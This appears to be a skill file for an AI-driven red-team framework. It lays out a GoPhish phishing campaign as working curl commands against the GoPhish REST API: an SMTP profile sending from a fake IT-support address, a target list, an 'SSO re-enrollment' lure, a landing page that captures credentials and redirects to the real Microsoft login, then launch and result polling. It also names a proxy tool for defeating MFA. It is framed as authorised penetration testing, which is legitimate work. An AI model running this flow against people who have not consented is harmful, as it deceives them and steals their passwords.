---
name: "GoPhish Campaign"
description: "Build and launch a tracked phishing campaign with the GoPhish REST API — sending profile, groups, email template, landing page, launch, and event polling."
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# GoPhish Campaign

GoPhish drives the credential-harvest landing-page flow and the
click/submit tracking the report needs. Use it for the "fake login
page" path; use `evilginx2-proxy` instead when you must defeat MFA.

## Prerequisites

- GoPhish running in the testing host (`gophish` binary; admin API on
  `https://127.0.0.1:3333`, phish server on `:80/:443`).
- `GOPHISH_API_KEY` exported (read from the admin UI once).
- The `lure-deconfliction` handshake COMPLETE for this campaign.
- A sender domain with SPF/DKIM/DMARC (`lookalike-domain`) and a
  pretext (`pretext-engineering`).

## Flow (REST API)

```bash
API=https://127.0.0.1:3333/api
H="Authorization: Bearer $GOPHISH_API_KEY"

# 1. Sending profile (SMTP)
curl -sk -H "$H" -H 'Content-Type: application/json' $API/smtp/ -d '{
  "name":"eng-smtp","host":"smtp.lure-domain.example:587",
  "from_address":"it-support@lure-domain.example",
  "username":"...","password":"...","ignore_cert_errors":true}'

# 2. Target group (from plan/phisher/pretext.md shortlist)
curl -sk -H "$H" -H 'Content-Type: application/json' $API/groups/ -d '{
  "name":"wave1","targets":[{"email":"alice@acme.example","first_name":"Alice","last_name":"R"}]}'

# 3. Email template (include the X-Engagement header + opt-out URL)
curl -sk -H "$H" -H 'Content-Type: application/json' $API/templates/ -d '{
  "name":"sso-migration","subject":"Action needed: SSO re-enrollment",
  "html":"<a href=\"{{.URL}}\">Re-enroll</a> {{.Tracker}}"}'

# 4. Landing page (capture creds, then redirect to the real site)
curl -sk -H "$H" -H 'Content-Type: application/json' $API/pages/ -d '{
  "name":"sso-landing","html":"<form>...</form>",
  "capture_credentials":true,"redirect_url":"https://login.microsoftonline.com"}'

# 5. Launch
curl -sk -H "$H" -H 'Content-Type: application/json' $API/campaigns/ -d '{
  "name":"acme-wave1","template":{"name":"sso-migration"},
  "page":{"name":"sso-landing"},"smtp":{"name":"eng-smtp"},
  "url":"https://login.acme-portal.example","groups":[{"name":"wave1"}]}'

# 6. Poll results
curl -sk -H "$H" $API/campaigns/ | jq '.[].results[] | {email,status}'
```

## Evidence

Each submitted credential → `Credential` node linked to the `User`
node with an `OBTAINED_VIA` edge carrying the campaign id. Save the raw
GoPhish results JSON under `evidence/phisher/<campaign>.json`.
